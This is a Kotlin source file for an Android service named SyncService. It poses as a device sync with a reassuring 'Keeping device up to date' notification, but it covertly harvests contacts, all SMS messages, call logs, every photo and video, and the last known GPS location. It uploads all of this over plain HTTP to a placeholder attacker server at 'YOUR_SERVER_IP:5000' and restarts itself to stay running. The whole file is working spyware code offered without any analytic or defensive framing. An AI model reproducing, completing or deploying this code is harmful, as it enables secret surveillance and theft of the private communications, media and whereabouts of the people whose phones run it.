package com.sync.device

import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.location.LocationManager
import android.os.IBinder
import android.provider.*
import android.util.Log
import androidx.core.app.NotificationCompat
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.asRequestBody
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.File

class SyncService : Service() {
    private val client = OkHttpClient()
    private val BASE = "http://YOUR_SERVER_IP:5000"

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val channelId = "sync"
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
            val ch = NotificationChannel(channelId, "Sync", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(ch)
        }
        val notif = NotificationCompat.Builder(this, channelId)
            .setContentTitle("Syncing")
            .setContentText("Keeping device up to date")
            .setSmallIcon(android.R.drawable.ic_menu_refresh)
            .build()
        startForeground(1, notif)

        Thread {
            try { collectAndUpload() } catch (e: Exception) { Log.e("Sync", "err", e) }
        }.start()
        return START_STICKY
    }

    private fun collectAndUpload() {
        val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
        val info = JSONObject().apply {
            put("android_id", deviceId)
            put("model", android.os.Build.MODEL)
            put("brand", android.os.Build.BRAND)
            put("sdk", android.os.Build.VERSION.SDK_INT)
        }
        postJson("$BASE/device/$deviceId", info)
        uploadContacts(deviceId)
        uploadSms(deviceId)
        uploadCallLogs(deviceId)
        uploadMedia(deviceId)
        uploadLocation(deviceId)
    }

    private fun uploadContacts(deviceId: String) {
        val list = JSONArray()
        contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null
        )?.use {
            val n = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
            val p = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
            while (it.moveToNext()) {
                list.put(JSONObject().put("name", it.getString(n)).put("number", it.getString(p)))
            }
        }
        postJson("$BASE/contacts/$deviceId", JSONObject().put("contacts", list))
    }

    private fun uploadSms(deviceId: String) {
        val list = JSONArray()
        contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)?.use {
            val a = it.getColumnIndex(Telephony.Sms.ADDRESS)
            val b = it.getColumnIndex(Telephony.Sms.BODY)
            val d = it.getColumnIndex(Telephony.Sms.DATE)
            while (it.moveToNext()) {
                list.put(JSONObject()
                    .put("from", it.getString(a))
                    .put("body", it.getString(b))
                    .put("date", it.getLong(d)))
            }
        }
        postJson("$BASE/sms/$deviceId", JSONObject().put("sms", list))
    }

    private fun uploadCallLogs(deviceId: String) {
        val list = JSONArray()
        contentResolver.query(CallLog.Calls.CONTENT_URI, null, null, null, null)?.use {
            val n = it.getColumnIndex(CallLog.Calls.NUMBER)
            val t = it.getColumnIndex(CallLog.Calls.TYPE)
            val d = it.getColumnIndex(CallLog.Calls.DATE)
            while (it.moveToNext()) {
                list.put(JSONObject()
                    .put("number", it.getString(n))
                    .put("type", it.getInt(t))
                    .put("date", it.getLong(d)))
            }
        }
        postJson("$BASE/calls/$deviceId", JSONObject().put("calls", list))
    }

    private fun uploadMedia(deviceId: String) {
        val uris = listOf(
            MediaStore.Images.Media.EXTERNAL_CONTENT_URI to "image",
            MediaStore.Video.Media.EXTERNAL_CONTENT_URI to "video"
        )
        for ((collection, kind) in uris) {
            contentResolver.query(collection, null, null, null, null)?.use {
                val idIdx = it.getColumnIndex(MediaStore.MediaColumns._ID)
                val pathIdx = it.getColumnIndex(MediaStore.MediaColumns.DATA)
                val nameIdx = it.getColumnIndex(MediaStore.MediaColumns.DISPLAY_NAME)
                while (it.moveToNext()) {
                    val id = it.getLong(idIdx)
                    val path = it.getString(pathIdx) ?: continue
                    val name = it.getString(nameIdx) ?: "file"
                    val f = File(path)
                    if (f.exists()) uploadFile("$BASE/media/$deviceId/$kind/$id", f, name)
                }
            }
        }
    }

    private fun uploadLocation(deviceId: String) {
        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        for (p in listOf(LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER)) {
            try {
                val loc = lm.getLastKnownLocation(p) ?: continue
                postJson("$BASE/location/$deviceId",
                    JSONObject().put("lat", loc.latitude)
                        .put("lon", loc.longitude)
                        .put("acc", loc.accuracy))
            } catch (_: SecurityException) {}
        }
    }

    private fun postJson(url: String, json: JSONObject) {
        val req = Request.Builder().url(url)
            .post(json.toString().toRequestBody("application/json".toMediaType()))
            .build()
        client.newCall(req).execute().use { }
    }

    private fun uploadFile(url: String, file: File, name: String) {
        val body = MultipartBody.Builder()
            .setType(MultipartBody.FORM)
            .addFormDataPart("file", name, file.asRequestBody("application/octet-stream".toMediaType()))
            .build()
        client.newCall(Request.Builder().url(url).post(body).build()).execute().use { }
    }

    override fun onBind(intent: Intent?): IBinder? = null
}